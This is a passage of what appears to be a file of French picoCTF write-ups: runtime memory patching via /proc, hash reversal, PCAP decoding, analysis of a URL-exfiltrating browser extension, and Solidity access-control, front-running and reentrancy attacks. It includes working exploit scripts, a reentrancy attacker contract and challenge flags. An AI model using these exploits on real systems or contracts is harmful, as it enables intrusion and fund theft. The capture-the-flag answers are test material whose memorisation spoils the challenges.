3. Une table de pointeurs de fonctions utilisee via adresse \`base + 0x4120\`.
4. Beaucoup de petites fonctions de la forme :
   - compare le caractere d'entree a une constante (\`'a'\`, \`'b'\`, ..., \`'Z'\`, \`'0'\`, etc.)
   - retourne 1 si egal, sinon 0.

Exemple logique simplifiee :

\`\`\`c
for (i = 0; i < 33; i++) {
  sleep(1);
  fn = table_fonctions[ permutation[i] ];
  ok = fn(argv[1][i]);
  if (!ok) fail();
}
\`\`\`

A la fin :

- si la longueur est > 33 => \`Incorrect\`
- si tout est correct sur 33 chars => \`Correct\`

---

## 4. Pourquoi le reverse "classique" ne suffit pas

En lisant uniquement le fichier ELF local, on peut reconstruire :

- les fonctions comparatrices (\`a-z\`, \`A-Z\`, \`0-9\`, \`_\`, \`{\`, \`}\`)
- la permutation fixe (\`0x4020\`)

Mais en pratique, le binaire **reconfigure dynamiquement** la table de pointeurs et/ou son etat pendant l'execution.  
Resultat :

- un candidat calcule "a froid" peut echouer,
- un candidat calcule sur un process puis rejoue sur un autre process echoue aussi,
- on observe des sorties "partiellement correctes" quand le timing est proche.

Donc il faut une approche **in-process** et **en temps reel**.

---

## 5. Strategie gagnante

L'idee :

1. Lancer le binaire avec un argument placeholder de 33 \`A\`.
2. Pendant qu'il tourne, lire \`/proc/<pid>/mem\`.
3. A chaque instant :
   - lire permutation + table de pointeurs courantes,
   - reconstruire la chaine attendue **a cet instant**,
   - reecrire cette chaine directement sur \`argv[1]\` en memoire (stack du process).
4. Repeter tres rapidement (ex: toutes les 5 ms) pour "suivre" l'etat du checker.

Comme chaque verification dort 1 seconde (\`sleep(1)\`), on a une fenetre pour recaler l'octet courant.

---

## 6. Script d'exploitation (version utilisee)

Script Python execute **sur l'hote distant** via SSH :

\`\`\`python
import os,sys,struct,time,subprocess
BIN='/home/ctf-player/ad7e550b'
PLACE='A'*33
p=subprocess.Popen([BIN, PLACE], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
pid=p.pid

# map adresse_fonction -> caractere compare
mp={}
a=0x11d5
for c in b'abcdefghijklmnopqrstuvwxyz': mp[a]=chr(c); a+=0x1d
a=0x14c7
for c in b'ABCDEFGHIJKLMNOPQRSTUVWXYZ': mp[a]=chr(c); a+=0x1d
a=0x17b9
for c in b'0123456789': mp[a]=chr(c); a+=0x1d
mp[0x18db]='_'; mp[0x18f8]='{'; mp[0x1915]='}'

# wait /proc
for _ in range(2000):
    if os.path.exists(f'/proc/{pid}/maps'):
        break
    time.sleep(0.001)

maps=open(f'/proc/{pid}/maps').read().splitlines()
base=int(maps[0].split('-')[0],16)
stack_line=[l for l in maps if '[stack]' in l][0]
ss,se=[int(x,16) for x in stack_line.split()[0].split('-')]

mem=open(f'/proc/{pid}/mem','r+b',buffering=0)
mem.seek(ss)
stack=mem.read(se-ss)
idx=stack.find(PLACE.encode())
if idx<0:
    print('ERR: placeholder not found')
    p.terminate()
    raise SystemExit(1)
arg_addr=ss+idx

record=['?']*33
start=time.monotonic()
next_i=0

while p.poll() is None:
    mem.seek(base+0x4020)
    perm=struct.unpack('<33I', mem.read(33*4))
    mem.seek(base+0x4120)
    raw=mem.read(33*8)
    ptr=[int.from_bytes(raw[i:i+8],'little') for i in range(0,len(raw),8)]

    out=[]
    ok=True
    for i in range(33):
        off=ptr[perm[i]]-base
        ch=mp.get(off)
        if ch is None:
            ok=False
            break
        out.append(ch)

    if ok:
        s=''.join(out)
        mem.seek(arg_addr)
        mem.write(s.encode())

        now=time.monotonic()-start
        while next_i<33 and now >= (next_i+1)-0.03:
            record[next_i]=s[next_i]
            next_i+=1

    time.sleep(0.005)

output=p.stdout.read() if p.stdout else ''
print(output)
print('RECOVERED_PASSWORD=' + ''.join(record))
print('EXIT_CODE=' + str(p.returncode))
\`\`\`

Commande d'execution typique :

\`\`\`bash
cat exploit.py | sshpass -p '1db87a14' ssh -p <PORT> ctf-player@dolphin-cove.picoctf.net python3 -
\`\`\`

---

## 7. Resultat observe

Sortie finale :

\`\`\`text
Correct
RECOVERED_PASSWORD=picoCTF{pr0cf5_d36ugg3r_c3033e3e}
\`\`\`

Flag :

\`\`\`text
picoCTF{pr0cf5_d36ugg3r_c3033e3e}
\`\`\`

---

## 8. Points techniques importants

1. Le message "only functions properly on the host" est litteral :  
   l'etat pertinent est dans le process distant, pas seulement dans l'ELF statique.

2. Le hint timing est aussi litteral :  
   sans synchronisation, on peut matcher certains caracteres mais pas tous.

3. L'ecriture directe dans \`argv[1]\` via \`/proc/<pid>/mem\` contourne la necessite d'une entree fixe unique.

4. Cette methode est robuste tant que :
   - on echantillonne assez vite (quelques ms),
   - on demarre l'instrumentation assez tot apres le spawn du process.

---

## 9. Version courte (resume)

- Reverse statique : identifier le schema (33 checks, permutation, fonctions compare).
- Constater que le mot de passe n'est pas exploitable de maniere statique stable.
- Faire un exploit runtime :
  - lire tables depuis \`/proc/<pid>/mem\`,
  - recalculer la chaine attendue en boucle,
  - patcher \`argv[1]\` en continu.
- Le binaire affiche \`Correct\`.
- Flag final : \`picoCTF{pr0cf5_d36ugg3r_c3033e3e}\`.
`
writeupContents["SecurepASS"] = `# picoCTF - Secure Password Database (200 pts)

## Énoncé
Le binaire \`system.out\` demande :
1. un mot de passe utilisateur,
2. sa longueur,
3. puis un hash pour accéder au compte.

Indice officiel : **How does the hashing algorithm work?**

## Objectif
Trouver la valeur de hash attendue pour passer la vérification et afficher le contenu de \`flag.txt\`.

## 1) Reconnaissance rapide

\`\`\`bash
file system.out
strings -n 6 system.out | head -n 40
nm -n system.out | rg "hash|make_secret|main|obf_bytes"
\`\`\`

Constats utiles :
- ELF 64-bit non strip.
- Fonctions symbolisées : \`hash\`, \`make_secret\`, \`main\`.
- Présence de \`flag.txt\` dans les strings.
- Le mot \`heartbleed.c\` apparaît aussi : c'est un indice sur une fuite mémoire de type Heartbleed.

## 2) Reverse des fonctions critiques

### \`hash\`
Désassemblage (résumé) :
- Initialisation : \`h = 0x1505\`.
- Pour chaque octet \`c\` de la chaîne jusqu'au \`\\0\` :
  - \`h = (h << 5) + h + c\`
  - donc \`h = h * 33 + c\`

Pseudo-code :

\`\`\`c
unsigned long hash(char *s) {
    unsigned long h = 0x1505;
    while (*s) {
        h = h * 33 + (unsigned char)(*s);
        s++;
    }
    return h;
}
\`\`\`

C'est une variante du hash DJB2 (seed modifié).

### \`make_secret\`
\`make_secret\` lit des octets obfusqués dans \`obf_bytes\` et les dé-obfusque avec XOR \`0xAA\`, puis applique \`hash()\` dessus.

Dans \`.rodata\`, \`obf_bytes\` vaut :

\`\`\`text
c3 ff c8 c2 92 9b 8b c0 80 c2 c4 8b 00
\`\`\`

Donc la chaîne secrète est :

\`\`\`text
iUbh81!j*hn!
\`\`\`

(chaque octet XOR 0xAA)

## 3) Hash attendu

On applique la fonction précédente sur \`iUbh81!j*hn!\` :

\`\`\`python
s = b"iUbh81!j*hn!"
h = 0x1505
for c in s:
    h = (h * 33 + c) & ((1<<64)-1)
print(h)
\`\`\`

Résultat :

\`\`\`text
15237662580160011234
\`\`\`

C'est la valeur à entrer à l'étape "Enter your hash to access your account!".

## 4) Pourquoi la longueur est intéressante (aspect Heartbleed)

Le programme :
- copie votre mot de passe dans un buffer heap,
- vous demande une longueur,
- puis affiche cette quantité d'octets depuis le buffer.

Si vous donnez une longueur plus grande que votre vrai mot de passe, il lit au-delà et peut divulguer des octets voisins en mémoire (comportement type Heartbleed).
Ici, on n'en a même pas besoin pour finir : le reverse statique suffit pour extraire le secret et calculer son hash.

## 5) Validation locale (avec Docker Linux)
Le binaire est ELF Linux, donc sur macOS il faut l'exécuter dans un conteneur Linux x86_64.

\`\`\`bash
docker run --rm --platform linux/amd64 \\
  -v "$PWD":/work -w /work ubuntu:24.04 \\
  bash -lc "chmod +x system.out; printf 'aaaa\\n4\\n15237662580160011234\\n' | ./system.out"
\`\`\`

Avec un \`flag.txt\` présent dans le dossier monté, le programme affiche le flag.

## Réponse exploitable
Valeur de hash à fournir :

\`\`\`text
15237662580160011234
\`\`\`

Flag picoCTF :

\`\`\`text
picoCTF{<contenu_de_flag.txt_apres_validation>}
\`\`\`

## Notes sur le debug info fourni
\`debug info: [u:776089 e:79 p:107237 c:708 i:298235]\` n'est pas nécessaire pour terminer si on reverse \`make_secret\` + \`hash\` directement. La résolution déterministe est celle ci-dessus.
`
writeupContents["Silent"] = `# Silent Stream - Writeup detaille

## Infos challenge
- **Nom**: Silent Stream
- **Categorie**: Forensics / Reverse
- **Objectif**: Reconstituer un fichier transfere via PCAP, a partir d'un script d'encodage fourni.

## TL;DR
Le script encode chaque octet avec:

\`\`\`python
encoded = (b + key) % 256
\`\`\`

Donc le decodage est:

\`\`\`python
decoded = (encoded - key) % 256
\`\`\`

Ici \`key = 42\` (valeur par defaut dans \`simulate_flag_transfer\`).

En extrayant \`tcp.payload\` de tous les paquets, puis en appliquant la soustraction modulo 256, on reconstruit un JPEG contenant le flag:

\`picoCTF{tr4ck_th3_tr4ff1c_2e5a2c18}\`

## 1) Analyse du script fourni
Fichier: \`encrypt.py\`

Points importants:
- \`encode_byte(b, key)\` renvoie \`(b + key) % 256\`
- Le transfert simule l'envoi octet par octet
- \`simulate_flag_transfer("flag.txt")\` est appele sans key explicite
- Donc **key = 42** (parametre par defaut)

Conclusion: les octets presents dans le trafic sont des octets encodes par addition modulo 256.

## 2) Analyse rapide du PCAP
Le PCAP contient un flux TCP unique (\`10.10.10.10:12345 -> 10.10.10.11:9000\`) avec donnees applicatives.

Commande utile:

\`\`\`bash
tshark -r packets.pcap -T fields -e tcp.payload
\`\`\`

Cette commande sort le payload TCP en hex pour chaque paquet.

## 3) Reconstruction du fichier
Strategie:
1. Concatener tous les \`tcp.payload\` (hex) dans l'ordre des paquets
2. Convertir en bytes
3. Decoder chaque octet avec \`(x - 42) % 256\`
4. Sauver le resultat dans un fichier binaire
5. Identifier le type avec \`file\`

### Script de solve (reproductible)
\`\`\`python
#!/usr/bin/env python3
import subprocess

KEY = 42

hex_lines = subprocess.check_output(
    ["tshark", "-r", "packets.pcap", "-T", "fields", "-e", "tcp.payload"]
).decode().splitlines()

hex_stream = "".join(h.strip() for h in hex_lines if h.strip())
encoded = bytes.fromhex(hex_stream)
decoded = bytes((b - KEY) % 256 for b in encoded)

with open("decoded.jpg", "wb") as f:
    f.write(decoded)

print(f"[+] Encoded bytes: {len(encoded)}")
print("[+] Wrote: decoded.jpg")
\`\`\`

Execution:

\`\`\`bash
python3 solve.py
file decoded.jpg
\`\`\`

Resultat attendu:
- \`decoded.jpg: JPEG image data, JFIF ...\`

## 4) Extraction du flag
En ouvrant l'image reconstruite, le texte du flag apparait au centre.

Attention au piege visuel OCR:
- \`tr4ffic\` semble plausible, mais la bonne chaine est \`tr4ff1c\` (chiffre **1** et pas lettre **i**)

## Flag final
\`picoCTF{tr4ck_th3_tr4ff1c_2e5a2c18}\`

## Notes / pieges
- Le format donne dans l'enonce peut etre trompeur; verifier toujours la lecture exacte des caracteres.
- Ne pas sur-interpreter les \`debug info\` si la logique d'encodage est deja explicite dans le script.
- L'ordre des paquets est crucial: il faut respecter l'ordre du flux lors de la concatenation.
`
writeupContents["The Add"] = `# The Add/On Trap - Writeup détaillé

## Informations du challenge

- **Nom**: The Add/On Trap
- **Catégorie**: Reverse / Web Extension Analysis
- **Points**: 200
- **Auteur**: Alessandro Greco aka Aleff
- **Fichier fourni**: \`suspicious.zip\` (mot de passe: \`picoctf\`)
- **Format attendu**: \`picoCTF{...}\`

## Objectif

Analyser une extension navigateur (format \`.xpi\`) pour retrouver un flag caché dans son code/comportement.

Le challenge insiste sur les risques d'exfiltration de données par les extensions.

## Hints et intuition

Hints donnés:

1. *What kind of file is one ending in .xpi?*
2. *Which modern Python scheme uses url-safe Base64 32-byte keys?*

Interprétation:

- Un fichier \`.xpi\` est une archive (zip) d'extension Firefox.
- La mention de clé Base64 url-safe de 32 bytes pointe très fortement vers **Fernet** (\`cryptography.fernet\` en Python).

## Étape 1 - Extraction des fichiers

Le zip principal est protégé par mot de passe:

\`\`\`bash
unzip -P picoctf -o suspicious.zip -d extracted
\`\`\`

On obtient:

\`\`\`text
extracted/56102ec0438646c68605-1.0.xpi
\`\`\`

Puis extraction du \`.xpi\`:

\`\`\`bash
unzip -o extracted/56102ec0438646c68605-1.0.xpi -d extracted/xpi
\`\`\`

Fichiers intéressants:

- \`extracted/xpi/manifest.json\`
- \`extracted/xpi/background/main.js\`
- \`extracted/xpi/assets/script.js\`
- \`extracted/xpi/popup.html\`

## Étape 2 - Lecture du code de l'extension

Dans \`background/main.js\`, on trouve:

- un listener \`browser.webNavigation.onCompleted.addListener(logOnCompleted);\`
- une tentative d'exfiltration de chaque URL visitée (\`details.url\`)
- une variable \`key\`:

\`\`\`js
const key="cGljb0NURnt5b3UncmUgb24gdGhlIHJpZ2h0IHRyYX0="
\`\`\`

- une variable \`webhookUrl\` qui ressemble à un token Fernet:

\`\`\`js
const webhookUrl='gAAAAABmfRjwFKUB-X3GBBqaN1tZYcPg5oLJVJ5XQHFogEgcRSxSis1e4qwicAKohmjqaD-QG8DIN5ie3uijCVAe3xiYmoEHlxATWUP3DC97R00Cgkw4f3HZKsP5xHewOqVPH8ap9FbE'
\`\`\`

Le commentaire développeur est explicite:

> Secret key must be 32 url-safe base64-encoded bytes!

Ce commentaire confirme l'indice Fernet.

## Étape 3 - Vérification de la clé

Décodage Base64 url-safe de \`key\`:

\`\`\`python
import base64
s = "cGljb0NURnt5b3UncmUgb24gdGhlIHJpZ2h0IHRyYX0="
raw = base64.urlsafe_b64decode(s)
print(raw, len(raw))
print(raw.decode())
\`\`\`

Résultat:

\`\`\`text
b"picoCTF{you're on the right tra}" 32
picoCTF{you're on the right tra}
\`\`\`

On voit:

- la sortie fait **32 bytes**, exactement ce que Fernet exige (après décodage de la clé)
- la chaîne ressemble à un "faux flag / flag incomplet", piste volontaire du challenge

## Étape 4 - Déchiffrement Fernet du token

Script Python:

\`\`\`python
from cryptography.fernet import Fernet

key = b"cGljb0NURnt5b3UncmUgb24gdGhlIHJpZ2h0IHRyYX0="
token = b"gAAAAABmfRjwFKUB-X3GBBqaN1tZYcPg5oLJVJ5XQHFogEgcRSxSis1e4qwicAKohmjqaD-QG8DIN5ie3uijCVAe3xiYmoEHlxATWUP3DC97R00Cgkw4f3HZKsP5xHewOqVPH8ap9FbE"

print(Fernet(key).decrypt(token).decode())
\`\`\`

Sortie:

\`\`\`text
picoCTF{Us3_4dd/0ns_v3ry_c4r3fully1}
\`\`\`

## Flag

\`\`\`text
picoCTF{Us3_4dd/0ns_v3ry_c4r3fully1}
\`\`\`

## Pourquoi ça marche

- L'extension veut exfiltrer les URLs visitées vers un webhook.
- Le webhook est chiffré côté client pour "cacher" la destination.
- Mais la clé est hardcodée dans l'extension.
- Donc n'importe qui peut déchiffrer la valeur.

## Leçon sécurité

Une "secret key" embarquée côté client n'est pas un secret.  
Tout utilisateur (ou analyste) peut extraire le code de l'extension, récupérer la clé, et déchiffrer les données.

## Reproduction rapide (TL;DR)

\`\`\`bash
unzip -P picoctf suspicious.zip -d extracted
unzip extracted/56102ec0438646c68605-1.0.xpi -d extracted/xpi
\`\`\`

Inspecter \`extracted/xpi/background/main.js\`, puis:

\`\`\`python
from cryptography.fernet import Fernet
print(Fernet(b"cGljb0NURnt5b3UncmUgb24gdGhlIHJpZ2h0IHRyYX0=").decrypt(
    b"gAAAAABmfRjwFKUB-X3GBBqaN1tZYcPg5oLJVJ5XQHFogEgcRSxSis1e4qwicAKohmjqaD-QG8DIN5ie3uijCVAe3xiYmoEHlxATWUP3DC97R00Cgkw4f3HZKsP5xHewOqVPH8ap9FbE"
).decode())
\`\`\`

Résultat final: \`picoCTF{Us3_4dd/0ns_v3ry_c4r3fully1}\`.
`
writeupContents["Access Control"] = `# Access_Control - Writeup detaille

## Enonce

Le challenge fournit un contrat Solidity cense proteger un flag. L'idee affichee est simple: seul le proprietaire (\`owner\`) doit pouvoir reveler le flag.

Indices utiles:

- "Wait, maybe you can be the owner?"
- Instance Ethereum a la demande
- Contrat source fourni localement

Objectif: obtenir le flag \`picoCTF{...}\`.

## Source du contrat

Fichier: [AccessControl.sol](/Users/wizard/Desktop/picot/blockchain/accescontrol/AccessControl.sol)

\`\`\`solidity
pragma solidity ^0.8.0;

contract AccessControl {
    address public owner;
    string private flag;
    
    bool public revealed;

    event OwnerChanged(address indexed oldOwner, address indexed newOwner);
    event FlagRevealed(string flag);

    constructor(string memory _flag) {
        owner = msg.sender;
        flag = _flag;
        revealed = false;
    }

    function changeOwner(address _newOwner) public {
        address oldOwner = owner;
        owner = _newOwner;
        emit OwnerChanged(oldOwner, _newOwner);
    }

    function solve() public {
        require(msg.sender == owner, "Only the owner can get the flag.");
        
        if (!revealed) {
            revealed = true;
            emit FlagRevealed(flag);
        }
    }

    function getFlag() public view returns (string memory) {
        require(revealed, "Challenge not yet solved!");
        return flag;
    }
}
\`\`\`

## Analyse de la vulnerabilite

Le contrat veut proteger \`solve()\` avec:

\`\`\`solidity
require(msg.sender == owner, "Only the owner can get the flag.");
\`\`\`

Sur le principe, c'est correct: seul \`owner\` peut appeler \`solve()\`.

Le probleme est ailleurs:

\`\`\`solidity
function changeOwner(address _newOwner) public {
    address oldOwner = owner;
    owner = _newOwner;
    emit OwnerChanged(oldOwner, _newOwner);
}
\`\`\`

Cette fonction est \`public\` et ne verifie jamais que l'appelant est le proprietaire actuel.

Il manque une condition du type:

\`\`\`solidity
require(msg.sender == owner, "Not owner");
\`\`\`

Consequence immediate:

1. N'importe qui peut appeler \`changeOwner(...)\`
2. N'importe qui peut se definir comme nouveau proprietaire
3. Une fois proprietaire, il peut appeler \`solve()\`
4. Le flag est alors revele

Le hint du challenge donne pratiquement la direction: "maybe you can be the owner?"

## Scenario d'exploitation

L'exploitation normale est tres courte:

1. Recuperer l'adresse du contrat challenge
2. Appeler \`changeOwner(mon_adresse)\`
3. Appeler \`solve()\` depuis cette meme adresse
4. Recuperer le flag via l'evenement \`FlagRevealed\` ou \`getFlag()\`

## ABI minimale utile

On n'a besoin que de trois fonctions:

- \`owner()\`
- \`changeOwner(address)\`
- \`solve()\`
- \`getFlag()\`

Signatures:

\`\`\`text
owner() -> address
changeOwner(address)
solve()
getFlag() -> string
\`\`\`

## Exploitation logique avec cast

Si \`cast\` est disponible, la sequence est:

\`\`\`bash
cast call <CONTRACT> "owner()(address)" --rpc-url http://lonely-island.picoctf.net:50344
cast send <CONTRACT> "changeOwner(address)" <YOUR_ADDRESS> --private-key <YOUR_PRIVATE_KEY> --rpc-url http://lonely-island.picoctf.net:50344
cast send <CONTRACT> "solve()" --private-key <YOUR_PRIVATE_KEY> --rpc-url http://lonely-island.picoctf.net:50344
cast call <CONTRACT> "getFlag()(string)" --rpc-url http://lonely-island.picoctf.net:50344
\`\`\`

## Ce qui a ete observe sur cette instance

En interrogeant directement le noeud RPC:

\`\`\`bash
curl -s -X POST http://lonely-island.picoctf.net:50344 \\
  -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_blockNumber","params":[],"id":1}'
\`\`\`

Le noeud a retourne:

\`\`\`json
{"jsonrpc":"2.0","id":1,"result":"0x2"}
\`\`\`

Donc la chaine etait tres petite au moment de l'analyse. Il etait alors simple d'inspecter les blocs \`0x0\`, \`0x1\` et \`0x2\`.

Le bloc \`0x1\` contenait une transaction de creation de contrat (\`"to": null\`), donc probablement le deploiement du challenge.

La receipt de cette transaction donnait l'adresse du contrat:

\`\`\`text
0x6d8da4b12d658a36909ec1c75f81e54b8db4ebf9
\`\`\`

## Fuite additionnelle: le flag est dans les calldata de deploiement

Sur cette instance precise, il y avait un second probleme: le flag apparaissait deja dans l'input de la transaction de deploiement.

Pourquoi?

Parce que le constructeur prend:

\`\`\`solidity
constructor(string memory _flag)
\`\`\`

En Ethereum, les arguments du constructeur sont appendus au bytecode de creation dans les calldata de la transaction de deploiement. Si quelqu'un peut lire cette transaction, il peut souvent retrouver la valeur passee au constructeur.

Ici, la fin de l'input contenait:

\`\`\`text
7069636f4354467b695f63346e5f62335f30776e33725f39396334343132377d
\`\`\`

Conversion hex -> ASCII:

\`\`\`text
picoCTF{i_c4n_b3_0wn3r_99c44127}
\`\`\`

Donc, meme sans appeler \`solve()\`, le flag etait deja expose par les donnees de deploiement.

## Pourquoi cette fuite existe

Stocker un secret on-chain n'est pas possible de maniere reelle si ce secret est:

- passe au constructeur
- stocke dans une variable d'etat
- emis dans un evenement
- ou derivable a partir des transactions

\`private\` en Solidity ne veut pas dire "secret". Cela veut seulement dire "non accessible directement depuis un autre contrat Solidity". Les donnees restent visibles dans l'etat, les transactions, les traces ou le stockage brut.

## Conclusion securite

Le challenge contient en fait deux faiblesses:

1. **Controle d'acces casse**
   \`changeOwner()\` permet a n'importe qui de devenir proprietaire.

2. **Mauvais modele de secret on-chain**
   Le flag est passe au constructeur, donc il apparait dans les donnees de deploiement.

La premiere faiblesse est la faille logique voulue par le challenge.
La seconde est une fuite de secret encore plus directe.

## Flag

\`\`\`text
picoCTF{i_c4n_b3_0wn3r_99c44127}
\`\`\`

## Correctif minimal

Pour corriger la faille de logique:

\`\`\`solidity
function changeOwner(address _newOwner) public {
    require(msg.sender == owner, "Not owner");
    address oldOwner = owner;
    owner = _newOwner;
    emit OwnerChanged(oldOwner, _newOwner);
}
\`\`\`

Mais meme avec ce correctif, il ne faut jamais considerer un secret stocke on-chain comme reellement secret.

## Resume

- Le contrat protege \`solve()\` avec \`msg.sender == owner\`
- Mais \`changeOwner()\` est accessible a tout le monde
- On peut donc devenir \`owner\`, puis appeler \`solve()\`
- Sur cette instance, le flag etait aussi lisible directement dans les calldata du deploiement
- Flag final: \`picoCTF{i_c4n_b3_0wn3r_99c44127}\`
`
writeupContents["Front Running"] = `# picoCTF - Front_Running (300 pts)

## Résumé rapide
Le contrat valide une \`solution\` (pré-image) via un hash connu, puis n'autorise que \`studentAddress\` à récupérer le flag.  
L'idée du challenge: surveiller les transactions en attente (mempool), copier la même \`solution\`, et envoyer une transaction avec un gas plus agressif pour passer avant la victime.

Dans cette instance, on peut aussi récupérer le flag directement depuis le stockage du contrat (string courte packée), ce qui donne le flag final:

\`picoCTF{m3mp00l_h31st_bb7e7913}\`

---

## 1) Analyse du contrat

Fichier: \`FrontRunning.sol\`

Points importants:

1. \`targetHash\` est constant:
   - \`0xd781033f8619ec5d3ab5387d3ad9b87203acce775bc100b32bfbac009e596cd6\`
2. \`solve(string solution)\` vérifie:
   - \`!revealed\`
   - \`keccak256(abi.encodePacked(solution)) == targetHash\`
   - \`msg.sender == studentAddress\`
3. Si ok:
   - \`revealed = true\`
   - event \`FlagRevealed(flag)\`
4. \`getFlag()\` retourne \`flag\` seulement si \`revealed == true\`.

Conclusion: si on voit la bonne pré-image dans une transaction en attente, il suffit d'envoyer la même depuis \`studentAddress\` avec des frais supérieurs.

---

## 2) Connexion RPC et reconnaissance

Endpoint:
- \`http://candy-mountain.picoctf.net:63431\`

Exemples:

\`\`\`bash
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"web3_clientVersion","params":[],"id":1}' \\
  http://candy-mountain.picoctf.net:63431

curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_chainId","params":[],"id":1}' \\
  http://candy-mountain.picoctf.net:63431
\`\`\`

Résultat observé: réseau Hardhat (\`chainId = 0x7a69\`).

---

## 3) Observation des transactions

### Méthode attendue (mempool)
Normalement:
- \`txpool_content\`
- ou \`eth_subscribe\` (\`newPendingTransactions\`)
- puis \`eth_getTransactionByHash\` pour décoder \`input\`.

Ici, \`txpool_content\` n'était pas supporté sur ce backend.  
On a donc inspecté les blocs récents pour récupérer un appel \`solve(...)\` déjà miné.

Commande utile:

\`\`\`bash
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["latest",true],"id":1}' \\
  http://candy-mountain.picoctf.net:63431
\`\`\`

On y voit une tx vers le contrat avec selector \`0x76fe1e92\` (\`solve(string)\`) et une string encodée en ABI.

---

## 4) Vérification du contrat live

Adresse du contrat observée:
- \`0x5fbdb2315678afecb367f032d93f642f64180aa3\`

Vérifs:

\`\`\`bash
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_getCode","params":["0x5fbdb2315678afecb367f032d93f642f64180aa3","latest"],"id":1}' \\
  http://candy-mountain.picoctf.net:63431
\`\`\`

\`studentAddress\` (selector \`0x51830227\`):

\`\`\`bash
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x5fbdb2315678afecb367f032d93f642f64180aa3","data":"0x51830227"},"latest"],"id":1}' \\
  http://candy-mountain.picoctf.net:63431
\`\`\`

\`revealed\` (selector \`0xb8f31a81\`):

\`\`\`bash
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x5fbdb2315678afecb367f032d93f642f64180aa3","data":"0xb8f31a81"},"latest"],"id":1}' \\
  http://candy-mountain.picoctf.net:63431
\`\`\`

---

## 5) Extraction du flag depuis le storage (fallback qui a marché ici)

Layout du contrat:
- slot 0: \`owner\`
- slot 1: \`studentAddress\`
- slot 2: \`flag\` (string)
- slot 3: \`revealed\`

Lecture:

\`\`\`bash
curl -s -H 'Content-Type: application/json' \\
  --data '{"jsonrpc":"2.0","method":"eth_getStorageAt","params":["0x5fbdb2315678afecb367f032d93f642f64180aa3","0x2","latest"],"id":1}' \\
  http://candy-mountain.picoctf.net:63431
\`\`\`

Valeur trouvée:

\`0x7069636f4354467b6d336d7030306c5f68333173745f62623765373931337d3e\`

Décodage short string Solidity:
- le dernier octet \`0x3e\` encode \`len*2\` (donc \`len = 0x3e / 2 = 31\`)
- les 31 octets précédents = ASCII du flag

ASCII obtenu:

\`picoCTF{m3mp00l_h31st_bb7e7913}\`

---

## 6) Comment l'exploit front-running se fait en pratique (version générique)

1. Récupérer \`studentAddress\` + clé privée depuis la page "attacker credentials".
2. Surveiller mempool jusqu'à voir une tx \`solve(string)\` vers le contrat.
3. Extraire la même \`solution\` du calldata.
4. Signer et envoyer immédiatement une tx \`solve(solution)\` depuis \`studentAddress\` avec:
   - \`maxPriorityFeePerGas\` / \`gasPrice\` > victime
   - \`gasLimit\` suffisant
5. Si votre tx est minée avant, vous déclenchez \`FlagRevealed(flag)\`.

---

## 7) Flag final

\`picoCTF{m3mp00l_h31st_bb7e7913}\`

`
writeupContents["Reentrance"] = `# picoCTF - Reentrance (400 pts)

## 1. Résumé

Le contrat \`VulnBank\` est vulnérable à une attaque de **reentrancy** dans la fonction \`withdraw(uint amount)\`.
La faille provient de l’ordre des opérations : le contrat envoie les ETH à l’appelant **avant** de mettre à jour son solde interne.

En déployant un contrat attaquant avec un \`receive()\` qui rappelle \`withdraw()\` tant que la banque contient des fonds, on vide la vault jusqu’à \`0\`, ce qui active la révélation du flag.

Flag obtenu :

\`\`\`text
picoCTF{UpDaTe_St4ate5_1st_3d442952}
\`\`\`

---

## 2. Fichiers et contexte

Dans l’instance locale, on dispose de :

- [\`VulnBank.sol\`](/Users/wizard/Desktop/picot/blockchain/reentrancec/VulnBank.sol)
- [\`solve.js\`](/Users/wizard/Desktop/picot/blockchain/reentrancec/solve.js) (script d’exploitation que j’ai utilisé)

Réseau fourni par le challenge :

- RPC : \`http://crystal-peak.picoctf.net:57682\`

---

## 3. Analyse de la vulnérabilité

Extrait clé du contrat \`VulnBank\` :

\`\`\`solidity
function withdraw(uint amount) public {
    require(balances[msg.sender] >= amount, "Insufficient funds available");

    (bool sent, ) = msg.sender.call{value: amount}("");
    balances[msg.sender] -= amount;

    require(sent, "Transfer failed");

    if (!revealed && address(this).balance == 0) {
        revealed = true;
        emit FlagRevealed(flag);
    }
}
\`\`\`

### Pourquoi c’est vulnérable

- \`call{value: amount}("")\` transfère les fonds et peut exécuter le code du destinataire.
- Si \`msg.sender\` est un contrat, son \`receive()\`/\`fallback()\` peut rappeler \`withdraw()\`.
- La ligne critique \`balances[msg.sender] -= amount;\` arrive trop tard.

Conséquence : on peut retirer plusieurs fois avant la mise à jour réelle du solde.

---

## 4. Stratégie d’exploitation

1. Déployer un contrat attaquant qui stocke l’adresse de la banque et le montant de retrait unitaire.
2. Faire un dépôt initial (ex: \`1 ETH\`) dans \`VulnBank\` via le contrat attaquant.
3. Appeler \`withdraw(1 ETH)\` une première fois.
4. Dans \`receive()\`, tant que la banque a au moins \`1 ETH\`, rappeler \`withdraw(1 ETH)\`.
5. Une fois la banque vidée, \`revealed\` passe à \`true\`.
6. Lire \`getFlag()\`.

---

## 5. Contrat attaquant

Le script [\`solve.js\`](/Users/wizard/Desktop/picot/blockchain/reentrancec/solve.js) compile et déploie dynamiquement ce contrat :

\`\`\`solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

interface IVulnBank {
    function deposit() external payable;
    function withdraw(uint amount) external;
}

contract ReentranceAttacker {
    IVulnBank public bank;
    uint public amount;
    address public owner;

    constructor(address _bank, uint _amount) public {
        bank = IVulnBank(_bank);
        amount = _amount;
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value >= amount, "Need initial funds");
        bank.deposit{value: amount}();
        bank.withdraw(amount);
    }

    receive() external payable {
        if (address(bank).balance >= amount) {
            bank.withdraw(amount);
        }
    }
}
\`\`\`

---

## 6. Exécution pratique

### Préparation (dans ce workspace)

\`\`\`bash
npm init -y
npm install solc@0.6.12 ethers@6
\`\`\`

### Lancer l’exploit

\`\`\`bash
node /Users/wizard/Desktop/picot/blockchain/reentrancec/solve.js
\`\`\`

### Sortie obtenue

